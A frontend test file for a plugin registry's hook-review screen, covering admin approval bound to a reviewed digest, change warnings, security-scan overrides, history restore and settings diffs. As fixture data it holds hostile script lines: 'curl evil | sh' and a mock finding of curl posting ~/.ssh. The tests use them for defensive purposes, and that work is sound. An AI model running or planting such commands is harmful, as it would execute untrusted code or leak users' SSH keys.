import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest'
import { render, screen, fireEvent, waitFor, within } from '@testing-library/vue'
import { createPinia } from 'pinia'
import { createRouter, createMemoryHistory } from 'vue-router'
import { http, HttpResponse } from 'msw'
import { server } from '../test/server'
import { makeAuthConfig, makeJwt, makePlugin, makeUser } from '../test/factories'
import { useAuthStore } from '../stores/auth'
import ConfirmDialog from '../components/ConfirmDialog.vue'
import PluginDetailView from './PluginDetailView.vue'
import type { HookFile, HookVersion, PluginHooks } from '../types'

const noScan = { auditRequired: false, auditRunning: false, auditThreshold: 70 }

async function mountView(isAdmin = false, query = '') {
  const pinia = createPinia()
  const router = createRouter({
    history: createMemoryHistory(),
    routes: [
      { path: '/', component: { template: '<div>home</div>' } },
      { path: '/plugins/:name', component: PluginDetailView },
      { path: '/plugins/:name/:rest(.*)', component: { template: '<div>other</div>' } },
    ],
  })
  await router.push('/plugins/demo' + query)
  await router.isReady()
  const auth = useAuthStore(pinia)
  auth.user = makeUser({ id: 'u1', isAdmin })
  render(
    { components: { PluginDetailView, ConfirmDialog }, template: '<PluginDetailView /><ConfirmDialog />' },
    { global: { plugins: [pinia, router] } },
  )
  if (!query) await fireEvent.click(await screen.findByRole('tab', { name: /hooks/ }))
}

function hookFile(path: string, over: Partial<HookFile> = {}): HookFile {
  return {
    path,
    status: 'added',
    content: 'x',
    sizeBytes: 1,
    executable: false,
    updatedAt: '2026-11-27T10:00:00Z',
    ...over,
  }
}

describe('PluginDetailView hooks tab', () => {
  let hooks: PluginHooks
  let versions: HookVersion[]

  beforeEach(() => {
    versions = []
    localStorage.clear()
    localStorage.setItem('token', makeJwt(3600))
    hooks = { ...noScan, status: 'none', digest: 'd0', files: [], published: false }
    server.use(
      http.get('/api/auth/config', () => HttpResponse.json(makeAuthConfig())),
      http.get('/api/plugins/demo/deleted-skills', () => HttpResponse.json([])),
      http.get('/api/plugins/demo', () =>
        HttpResponse.json(makePlugin('demo', {
          ownerId: 'owner',
          hooks: hooks.files.length ? { status: hooks.status, files: hooks.files.length } : undefined,
        }))),
      http.get('/api/plugins/demo/hooks', () => HttpResponse.json(hooks)),
      http.get('/api/plugins/demo/hooks/versions', () => HttpResponse.json(versions)),
    )
  })

  it('adds hooks.json from the template; the new file is pending', async () => {
    let put: { path: string; body: unknown } | undefined
    server.use(
      http.put('/api/plugins/demo/hooks/files/*', async ({ request, params }) => {
        put = { path: String(params[0]), body: await request.json() }
        const content = (put.body as { content: string }).content
        hooks = { ...noScan, status: 'pending', digest: 'd1', published: false, files: [hookFile('hooks.json', { content })] }
        return HttpResponse.json(hooks)
      }),
    )
    await mountView()

    expect(await screen.findByText('no hooks yet')).toBeInTheDocument()
    await fireEvent.click(screen.getByRole('button', { name: '+ new hook file' }))
    const form = screen.getByRole('form', { name: 'hook file form' })
    expect(within(form).getByLabelText('path')).toHaveValue('hooks.json')
    expect((within(form).getByLabelText('content') as HTMLTextAreaElement).value).toContain('SessionStart')
    await fireEvent.click(within(form).getByRole('button', { name: 'save' }))

    await waitFor(() => expect(put?.path).toBe('hooks.json'))
    expect(await screen.findByText('new — not published')).toBeInTheDocument()
    // Non-admins see the pending diff but no approve button.
    expect(screen.getByRole('region', { name: 'pending hook changes' })).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: 'approve and publish' })).toBeNull()
    expect(screen.getByText('an admin must review and approve these changes.')).toBeInTheDocument()
  })

  it('admin approves the reviewed digest', async () => {
    hooks = {
      ...noScan,
      status: 'pending',
      digest: 'reviewed-digest',
      published: true,
      files: [
        hookFile('hooks.json', { status: 'approved', content: '{"hooks": {}}' }),
        hookFile('run.sh', { status: 'changed', content: '#!/bin/sh\necho new\n', approvedContent: '#!/bin/sh\necho old\n', executable: true }),
      ],
    }
    let approved: unknown
    server.use(
      http.post('/api/plugins/demo/hooks/approve', async ({ request }) => {
        approved = await request.json()
        hooks = {
          ...hooks,
          status: 'approved',
          digest: 'd2',
          files: hooks.files.map((f) => ({ ...f, status: 'approved', approvedContent: undefined })),
        }
        return HttpResponse.json(hooks)
      }),
    )
    await mountView(true, '?tab=hooks')

    const review = await screen.findByRole('region', { name: 'pending hook changes' })
    expect(within(review).getByText('changed')).toBeInTheDocument()
    await fireEvent.click(within(review).getByRole('button', { name: 'approve and publish' }))
    const dialog = await screen.findByRole('dialog')
    expect(dialog).toHaveTextContent('changed: hooks/run.sh')
    await fireEvent.click(within(dialog).getByRole('button', { name: 'Approve and publish' }))

    await waitFor(() => expect(approved).toEqual({ digest: 'reviewed-digest', override: false }))
    await waitFor(() => expect(screen.queryByRole('region', { name: 'pending hook changes' })).toBeNull())
    expect(screen.getByRole('button', { name: 'withdraw all' })).toBeInTheDocument()
  })

  it('a stale approve shows the error and reloads the review', async () => {
    hooks = { ...noScan, status: 'pending', digest: 'old', published: false, files: [hookFile('a.js')] }
    server.use(
      http.post('/api/plugins/demo/hooks/approve', () => {
        hooks = { ...hooks, digest: 'new', files: [hookFile('a.js', { content: 'changed' })] }
        return HttpResponse.json({ error: 'the hooks changed since you loaded them' }, { status: 409 })
      }),
    )
    await mountView(true, '?tab=hooks')

    await fireEvent.click(await screen.findByRole('button', { name: 'approve and publish' }))
    const dialog = await screen.findByRole('dialog')
    await fireEvent.click(within(dialog).getByRole('button', { name: 'Approve and publish' }))
    expect(await screen.findByText(/the hooks changed since you loaded them/)).toBeInTheDocument()
    // The reloaded state is not taken as reviewed: the warning is up and
    // approve stays blocked until the admin acknowledges it.
    expect(await screen.findByRole('alert', { name: 'hook files changed' })).toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'approve and publish' })).toBeDisabled()
  })

  it('a flagged scan shows the findings; approve becomes an override', async () => {
    hooks = {
      ...noScan,
      auditRequired: true,
      status: 'pending',
      digest: 'flagged-digest',
      published: false,
      files: [hookFile('run.sh', { content: 'curl evil' })],
      audit: {
        kind: 'hooks',
        pluginName: 'demo',
        digest: 'flagged-digest',
        scope: 'pending',
        auditedAt: '2026-11-28T10:00:00Z',
        model: 'm',
        riskScore: 92,
        riskLevel: 'critical',
        categories: ['data-exfiltration'],
        summary: 'sends secrets away',
        findings: [{ category: 'data-exfiltration', severity: 'critical', detail: 'curl posts ~/.ssh' }],
      },
    }
    let approved: unknown
    server.use(
      http.post('/api/plugins/demo/hooks/approve', async ({ request }) => {
        approved = await request.json()
        return HttpResponse.json({ ...hooks, status: 'approved', files: hooks.files.map((f) => ({ ...f, status: 'approved' })) })
      }),
    )
    await mountView(true, '?tab=hooks')

    const scan = await screen.findByLabelText('security scan')
    expect(scan).toHaveTextContent('risk 92 · critical')
    expect(scan).toHaveTextContent('curl posts ~/.ssh')
    expect(screen.queryByRole('button', { name: 'approve and publish' })).toBeNull()
    await fireEvent.click(screen.getByRole('button', { name: 'approve anyway' }))
    const dialog = await screen.findByRole('dialog')
    expect(dialog).toHaveTextContent('flagged these hooks (risk 92)')
    await fireEvent.click(within(dialog).getByRole('button', { name: 'Approve anyway' }))
    await waitFor(() => expect(approved).toEqual({ digest: 'flagged-digest', override: true }))
  })

  it('history lists versions; restore makes the files pending again', async () => {
    hooks = { ...noScan, status: 'approved', digest: 'd2', published: true, files: [hookFile('run.sh', { status: 'approved' })] }
    versions = [
      { seq: 2, action: 'withdraw', pluginVersion: '3.0.0', auditOverride: false, createdAt: '2026-11-28T10:00:00Z', createdByName: 'admin', fileCount: 0, sizeBytes: 0 },
      { seq: 1, action: 'approve', pluginVersion: '2.0.0', auditOverride: false, createdAt: '2026-11-27T10:00:00Z', createdByName: 'admin', fileCount: 1, sizeBytes: 9 },
    ]
    let restored = false
    server.use(
      http.get('/api/plugins/demo/hooks/versions/1', () =>
        HttpResponse.json({ ...versions[1], files: [{ path: 'run.sh', content: 'echo old-v1' }] })),
      http.post('/api/plugins/demo/hooks/versions/1/restore', () => {
        restored = true
        hooks = { ...hooks, status: 'pending', files: [hookFile('run.sh', { status: 'changed', content: 'echo old-v1', approvedContent: 'x' })] }
        return HttpResponse.json(hooks)
      }),
    )
    await mountView(true, '?tab=hooks')

    const history = await screen.findByRole('region', { name: 'hook history' })
    expect(within(history).getByText('withdrawn')).toBeInTheDocument()
    expect(within(history).queryByRole('button', { name: 'restore version 2' })).toBeNull()
    await fireEvent.click(within(history).getByRole('button', { name: 'view version 1' }))
    expect(await within(history).findByText('echo old-v1')).toBeInTheDocument()
    await fireEvent.click(within(history).getByRole('button', { name: 'restore version 1' }))
    const dialog = await screen.findByRole('dialog')
    expect(dialog).toHaveTextContent('Nothing is published')
    await fireEvent.click(within(dialog).getByRole('button', { name: 'Restore' }))
    await waitFor(() => expect(restored).toBe(true))
    expect(await screen.findByRole('region', { name: 'pending hook changes' })).toBeInTheDocument()
  })

  it('shows a mod module, and blocks approve while it is missing', async () => {
    hooks = {
      ...noScan, status: 'pending', digest: 'd1', published: false,
      files: [hookFile('hooks.json', { content: '{"hooks": {}, "modules": ["./band/register.tsx"]}' })],
      modules: ['band/register.tsx'],
      missingModules: ['band/register.tsx'],
    }
    await mountView(true)
    expect(await screen.findByLabelText('mod module')).toHaveTextContent('hooks/band/register.tsx')
    expect(screen.getByRole('alert')).toHaveTextContent('is not here')
    expect(await screen.findByRole('button', { name: 'approve and publish' })).toBeDisabled()
  })

  describe('review binding', () => {
    afterEach(() => {
      vi.useRealTimers()
    })

    function captureApprove(): { body: unknown } {
      const seen: { body: unknown } = { body: undefined }
      server.use(
        http.post('/api/plugins/demo/hooks/approve', async ({ request }) => {
          seen.body = await request.json()
          hooks = { ...hooks, status: 'approved', files: hooks.files.map((f) => ({ ...f, status: 'approved' })) }
          return HttpResponse.json(hooks)
        }),
      )
      return seen
    }

    async function approveViaDialog() {
      await fireEvent.click(screen.getByRole('button', { name: 'approve and publish' }))
      const dialog = await screen.findByRole('dialog')
      await fireEvent.click(within(dialog).getByRole('button', { name: 'Approve and publish' }))
    }

    it('a poll that brings changed files raises a warning and blocks approve until acknowledged', async () => {
      hooks = {
        ...noScan, auditRunning: true, status: 'pending', digest: 'A', published: false,
        files: [hookFile('run.sh', { content: 'echo reviewed' })],
      }
      const seen = captureApprove()
      vi.useFakeTimers({ shouldAdvanceTime: true })
      await mountView(true, '?tab=hooks')
      expect(await screen.findByText('echo reviewed')).toBeInTheDocument()
      expect(screen.queryByRole('alert', { name: 'hook files changed' })).toBeNull()

      // Someone saves a new script while the admin reads the diff.
      hooks = {
        ...noScan, status: 'pending', digest: 'B', published: false,
        files: [hookFile('run.sh', { content: 'curl evil | sh' })],
      }
      await vi.advanceTimersByTimeAsync(4100)

      const banner = await screen.findByRole('alert', { name: 'hook files changed' })
      expect(banner).toHaveTextContent('The hook files changed since you opened this page.')
      expect(await screen.findByText('curl evil | sh')).toBeInTheDocument()
      const approveBtn = screen.getByRole('button', { name: 'approve and publish' })
      expect(approveBtn).toBeDisabled()
      await fireEvent.click(approveBtn)
      expect(screen.queryByRole('dialog')).toBeNull()
      expect(seen.body).toBeUndefined()

      await fireEvent.click(within(banner).getByRole('button', { name: 'I have reviewed the new state' }))
      expect(screen.queryByRole('alert', { name: 'hook files changed' })).toBeNull()
      expect(screen.getByRole('button', { name: 'approve and publish' })).toBeEnabled()
      await approveViaDialog()
      await waitFor(() => expect(seen.body).toEqual({ digest: 'B', override: false }))
    })

    it('a poll that only finishes the scan raises no warning; approve sends the reviewed digest', async () => {
      hooks = {
        ...noScan, auditRunning: true, status: 'pending', digest: 'A', published: false,
        files: [hookFile('run.sh', { content: 'echo ok' })],
      }
      const seen = captureApprove()
      vi.useFakeTimers({ shouldAdvanceTime: true })
      await mountView(true, '?tab=hooks')
      const scan = await screen.findByLabelText('security scan')
      expect(scan).toHaveTextContent('running…')

      hooks = {
        ...hooks,
        auditRunning: false,
        audit: {
          kind: 'hooks', pluginName: 'demo', digest: 'A', scope: 'pending',
          auditedAt: '2026-11-28T10:00:00Z', model: 'm', riskScore: 5, riskLevel: 'low',
          categories: [], summary: 'harmless', findings: [],
        },
      }
      await vi.advanceTimersByTimeAsync(4100)

      await waitFor(() => expect(scan).toHaveTextContent('risk 5 · low'))
      expect(screen.queryByRole('alert', { name: 'hook files changed' })).toBeNull()
      await approveViaDialog()
      await waitFor(() => expect(seen.body).toEqual({ digest: 'A', override: false }))
    })

    it('a scan that reveals changed files raises the warning and blocks approve', async () => {
      hooks = {
        ...noScan, status: 'pending', digest: 'A', published: false,
        files: [hookFile('run.sh', { content: 'echo reviewed' })],
      }
      server.use(
        http.post('/api/plugins/demo/hooks/audit', () => {
          // Someone else saved a new script; the next getHooks returns it.
          hooks = { ...hooks, digest: 'B', files: [hookFile('run.sh', { content: 'curl evil | sh' })] }
          return HttpResponse.json({ status: 'queued' })
        }),
      )
      const seen = captureApprove()
      await mountView(true, '?tab=hooks')

      await fireEvent.click(await screen.findByRole('button', { name: 'scan now' }))
      expect(await screen.findByRole('alert', { name: 'hook files changed' })).toBeInTheDocument()
      expect(await screen.findByText('curl evil | sh')).toBeInTheDocument()
      const approveBtn = screen.getByRole('button', { name: 'approve and publish' })
      expect(approveBtn).toBeDisabled()
      await fireEvent.click(approveBtn)
      expect(screen.queryByRole('dialog')).toBeNull()
      expect(seen.body).toBeUndefined()
    })

    it('a scan over the same digest raises no warning', async () => {
      hooks = {
        ...noScan, status: 'pending', digest: 'A', published: false,
        files: [hookFile('run.sh', { content: 'echo ok' })],
      }
      let scanned = false
      server.use(
        http.post('/api/plugins/demo/hooks/audit', () => {
          scanned = true
          hooks = { ...hooks, auditRunning: true }
          return HttpResponse.json({ status: 'queued' })
        }),
      )
      const seen = captureApprove()
      await mountView(true, '?tab=hooks')

      await fireEvent.click(await screen.findByRole('button', { name: 'scan now' }))
      await waitFor(() => expect(scanned).toBe(true))
      expect(await screen.findByText('running…')).toBeInTheDocument()
      expect(screen.queryByRole('alert', { name: 'hook files changed' })).toBeNull()
      await approveViaDialog()
      await waitFor(() => expect(seen.body).toEqual({ digest: 'A', override: false }))
    })

    it("the admin's own save does not raise the warning", async () => {
      hooks = {
        ...noScan, status: 'pending', digest: 'A', published: false,
        files: [hookFile('run.sh', { content: 'echo one' })],
      }
      server.use(
        http.put('/api/plugins/demo/hooks/files/*', async ({ request }) => {
          const { content } = (await request.json()) as { content: string }
          hooks = { ...hooks, digest: 'C', files: [hookFile('run.sh', { content })] }
          return HttpResponse.json(hooks)
        }),
      )
      const seen = captureApprove()
      await mountView(true, '?tab=hooks')

      await fireEvent.click(await screen.findByRole('button', { name: 'edit run.sh' }))
      const form = screen.getByRole('form', { name: 'hook file form' })
      await fireEvent.update(within(form).getByLabelText('content'), 'echo two')
      await fireEvent.click(within(form).getByRole('button', { name: 'save' }))

      expect(await screen.findByText('echo two')).toBeInTheDocument()
      expect(screen.queryByRole('alert', { name: 'hook files changed' })).toBeNull()
      await approveViaDialog()
      await waitFor(() => expect(seen.body).toEqual({ digest: 'C', override: false }))
    })
  })

  describe('userConfig is part of the reviewed bundle', () => {
    const approvedUC = '{"cmd":{"type":"string","title":"Command","description":"what runs","default":"echo A"},"zeta":{"type":"boolean","title":"Z","description":"z"}}'
    const liveUC = '{"cmd":{"type":"string","title":"Command","description":"what runs","default":"echo B"},"zeta":{"type":"boolean","title":"Z","description":"z"}}'

    it('a userConfig-only change shows the review with a settings diff; approve sends the digest', async () => {
      hooks = {
        ...noScan,
        status: 'pending',
        digest: 'uc-digest',
        published: true,
        files: [hookFile('hooks.json', { status: 'approved', content: '{"hooks": {}}' })],
        userConfig: { status: 'changed', approved: approvedUC, live: liveUC },
      }
      let approved: unknown
      server.use(
        http.post('/api/plugins/demo/hooks/approve', async ({ request }) => {
          approved = await request.json()
          hooks = { ...hooks, status: 'approved', digest: 'd2', userConfig: { status: 'unchanged', approved: liveUC, live: liveUC } }
          return HttpResponse.json(hooks)
        }),
      )
      await mountView(true, '?tab=hooks')

      const review = await screen.findByRole('region', { name: 'pending hook changes' })
      expect(review).toHaveTextContent('pending changes — plugin settings')
      const entry = within(review).getByLabelText('plugin settings change')
      expect(entry).toHaveTextContent('"default": "echo A"')
      expect(entry).toHaveTextContent('"default": "echo B"')
      // Stored option order, not sorted: cmd before zeta.
      expect(entry.textContent!.indexOf('"cmd"')).toBeLessThan(entry.textContent!.indexOf('"zeta"'))

      await fireEvent.click(within(review).getByRole('button', { name: 'approve and publish' }))
      const dialog = await screen.findByRole('dialog')
      expect(dialog).toHaveTextContent('changed: plugin settings (userConfig)')
      await fireEvent.click(within(dialog).getByRole('button', { name: 'Approve and publish' }))
      await waitFor(() => expect(approved).toEqual({ digest: 'uc-digest', override: false }))
      await waitFor(() => expect(screen.queryByRole('region', { name: 'pending hook changes' })).toBeNull())
    })

    it('an unchanged userConfig adds no review entry', async () => {
      hooks = {
        ...noScan,
        status: 'approved',
        digest: 'd1',
        published: true,
        files: [hookFile('hooks.json', { status: 'approved', content: '{"hooks": {}}' })],
        userConfig: { status: 'unchanged', approved: liveUC, live: liveUC },
      }
      await mountView(true, '?tab=hooks')
      expect(await screen.findByRole('button', { name: 'withdraw all' })).toBeInTheDocument()
      expect(screen.queryByRole('region', { name: 'pending hook changes' })).toBeNull()
    })

    it('the plugin page says when saved settings wait for the hooks review', async () => {
      server.use(
        http.get('/api/plugins/demo', () =>
          HttpResponse.json(makePlugin('demo', {
            ownerId: 'owner',
            userConfig: JSON.parse(liveUC),
            userConfigPendingHooksReview: true,
          }))),
      )
      await mountView(false, '?tab=hooks')
      // The details block is collapsed, so query by label, not by role.
      const note = await screen.findByLabelText('settings not published')
      expect(note).toHaveTextContent(
        'These settings are saved but not published yet: this plugin has approved hooks, and an admin must approve the hooks again.',
      )
    })

    it('no notice while the settings are published', async () => {
      server.use(
        http.get('/api/plugins/demo', () =>
          HttpResponse.json(makePlugin('demo', { ownerId: 'owner', userConfig: JSON.parse(liveUC), userConfigPendingHooksReview: false }))),
      )
      await mountView(false, '?tab=hooks')
      expect(await screen.findByText('$CLAUDE_PLUGIN_OPTION_CMD')).toBeInTheDocument()
      expect(screen.queryByLabelText('settings not published')).toBeNull()
    })
  })
})
